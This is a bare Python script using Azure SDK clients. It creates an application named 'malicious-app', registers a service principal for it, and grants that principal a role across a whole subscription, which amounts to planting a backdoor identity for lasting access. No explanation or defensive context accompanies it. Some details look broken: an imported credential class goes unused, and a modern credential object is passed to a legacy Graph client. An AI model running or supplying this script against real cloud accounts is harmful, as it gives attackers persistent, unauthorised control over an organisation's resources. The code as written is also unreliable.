from azure.identity import DefaultAzureCredential
from azure.mgmt.authorization import AuthorizationManagementClient
from azure.graphrbac import GraphRbacManagementClient
from azure.graphrbac.models import ApplicationCreateParameters, ServicePrincipalCreateParameters, PasswordCredential
import uuid
# Authenticate using default credentials
credential = DefaultAzureCredential()
subscription_id = 'your-subscription-id'
tenant_id = 'your-tenant-id'
# Initialize the Graph RBAC and Authorization clients
graph_client = GraphRbacManagementClient(credential, tenant_id)
auth_client = AuthorizationManagementClient(credential, subscription_id)
# Create a new application
app_name = 'malicious-app'
app_params = ApplicationCreateParameters(display_name=app_name, identifier_uris=[f'http://{app_name}'])
application = graph_client.applications.create(app_params)
# Create a new service principal for the application
sp_params = ServicePrincipalCreateParameters(app_id=application.app_id)
service_principal = graph_client.service_principals.create(sp_params)
# Assign a role to the service principal
role_definition_id = '/subscriptions/your-subscription-id/providers/Microsoft.Authorization/roleDefinitions/your-role-definition-id'
scope = '/subscriptions/your-subscription-id'
assignment_name = str(uuid.uuid4())
auth_client.role_assignments.create(scope, assignment_name, {
    'role_definition_id': role_definition_id,
    'principal_id': service_principal.object_id
})
